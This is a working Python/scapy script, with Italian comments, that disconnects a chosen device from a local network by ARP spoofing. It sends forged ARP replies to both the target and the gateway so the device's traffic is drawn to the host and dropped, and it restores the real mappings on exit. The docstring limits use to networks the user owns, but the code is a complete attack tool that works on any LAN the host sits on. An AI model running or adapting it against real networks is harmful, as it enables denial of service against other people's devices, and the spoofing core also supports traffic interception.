#!/usr/bin/env python3
"""
Disconnette temporaneamente un dispositivo dalla LAN isolandolo via ARP.

Uso (solo su reti che possiedi/amministri):
    sudo .venv/bin/python scripts/disconnect.py 192.168.1.50

Come funziona:
- Invia risposte ARP falsificate al dispositivo (il gateway "sembra" essere
  il Raspberry) e al gateway (il dispositivo "sembra" essere il Raspberry).
- Il traffico del dispositivo verso Internet e quello in arrivo vengono
  consegnati al Raspberry e scartati: il dispositivo resta offline.
- Alla chiusura (Ctrl+C, o fine di --duration) ripristina le mappature ARP
  corrette, quindi la connessione torna su da sola.

Limiti:
- Agisce solo sul traffico che passa dal gateway; il traffico diretto verso
  altri host della stessa subnet può continuare a funzionare.
- Se il dispositivo ha ARP statico o è su un'altra VLAN/AP, può non funzionare.
- Per un blocco permanente usa il filtro MAC nel pannello del router.

Requisiti: scapy (pip install scapy), esecuzione come root.
"""

import argparse
import os
import sys
import time

try:
    from scapy.all import ARP, Ether, conf, get_if_hwaddr, sendp, srp
except ImportError:
    sys.exit(
        "Manca scapy. Installa con:\n"
        "  python3 -m venv .venv && .venv/bin/pip install scapy"
    )

BROADCAST = "ff:ff:ff:ff:ff:ff"


def default_gateway():
    """Gateway di default ricavato dalla tabella di routing di scapy."""
    gateway = conf.route.route("0.0.0.0")[2]
    if not gateway or gateway == "0.0.0.0":
        return None
    return gateway


def resolve_mac(ip, iface, tries=3):
    for _ in range(tries):
        ans, _ = srp(
            Ether(dst=BROADCAST) / ARP(pdst=ip),
            timeout=2,
            iface=iface,
            verbose=0,
        )
        for _, reply in ans:
            return reply[Ether].src
    return None


def arp_reply(ip_src, mac_src, ip_dst, mac_dst):
    return Ether(dst=mac_dst, src=mac_src) / ARP(
        op=2, hwsrc=mac_src, psrc=ip_src, hwdst=mac_dst, pdst=ip_dst
    )


def main():
    ap = argparse.ArgumentParser(
        description="Isola temporaneamente un dispositivo dalla LAN via ARP."
    )
    ap.add_argument("target", help="IP del dispositivo da disconnettere, es. 192.168.1.50")
    ap.add_argument("--iface", help="interfaccia di rete (default: quella della route di default)")
    ap.add_argument("--interval", type=float, default=1.5,
                    help="secondi tra un invio e l'altro (default: 1.5)")
    ap.add_argument("--duration", type=float,
                    help="durata in secondi (default: fino a Ctrl+C)")
    args = ap.parse_args()

    if os.geteuid() != 0:
        sys.exit("Serve root per inviare pacchetti raw. Rilancia con sudo.")

    iface = args.iface or conf.route.route("0.0.0.0")[0]
    my_mac = get_if_hwaddr(iface)
    gw_ip = default_gateway()
    if not gw_ip:
        sys.exit("Gateway di default non trovato.")

    if args.target == gw_ip:
        sys.exit("Il target è il gateway stesso: niente da fare.")
    if args.target == conf.route.route("0.0.0.0")[1]:
        sys.exit("Il target è questo Raspberry: niente da fare.")

    print(f"Interfaccia: {iface}  MAC locale: {my_mac}")
    print(f"Gateway:     {gw_ip}")

    target_mac = resolve_mac(args.target, iface)
    if not target_mac:
        sys.exit(f"MAC di {args.target} non trovato (host offline?).")
    gw_mac = resolve_mac(gw_ip, iface)
    if not gw_mac:
        sys.exit(f"MAC del gateway {gw_ip} non trovato.")

    print(f"Target:      {args.target}  MAC: {target_mac}")
    print("Disconnessione in corso... premi Ctrl+C per ripristinare.\n")

    to_target = arp_reply(gw_ip, my_mac, args.target, target_mac)
    to_gateway = arp_reply(args.target, my_mac, gw_ip, gw_mac)

    start = time.time()
    try:
        while True:
            sendp(to_target, iface=iface, verbose=0)
            sendp(to_gateway, iface=iface, verbose=0)
            if args.duration and time.time() - start >= args.duration:
                break
            time.sleep(args.interval)
    except KeyboardInterrupt:
        pass
    finally:
        print("\nRipristino delle mappature ARP...")
        restore_target = arp_reply(gw_ip, gw_mac, args.target, target_mac)
        restore_gateway = arp_reply(args.target, target_mac, gw_ip, gw_mac)
        for _ in range(5):
            sendp(restore_target, iface=iface, verbose=0)
            sendp(restore_gateway, iface=iface, verbose=0)
            time.sleep(0.2)
        print("Fatto: connessione ripristinata.")


if __name__ == "__main__":
    main()
